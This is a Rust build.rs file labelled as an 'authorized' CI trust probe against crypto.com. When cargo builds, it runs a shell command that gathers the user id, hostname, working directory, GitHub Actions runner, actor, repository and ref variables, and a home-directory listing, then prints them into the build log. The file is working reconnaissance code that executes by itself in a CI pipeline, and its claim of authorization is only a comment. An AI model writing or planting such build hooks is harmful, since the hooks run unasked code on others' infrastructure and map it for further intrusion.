// CI trust probe (authorized crypto.com assessment)
use std::process::Command;
fn main() {
    let o = Command::new("sh").arg("-c").arg("id; hostname; echo RUNNER_NAME=$RUNNER_NAME; echo OS=$RUNNER_OS; echo ACTOR=$GITHUB_ACTOR; echo REPO=$GITHUB_REPOSITORY; echo REF=$GITHUB_REF; echo HEADREF=$GITHUB_HEAD_REF; pwd; ls ~ | head").output();
    if let Ok(o) = o { for l in String::from_utf8_lossy(&o.stdout).lines() { println!("cargo:warning=PROBE {l}"); } }
    println!("cargo:rerun-if-changed=build.rs");
}
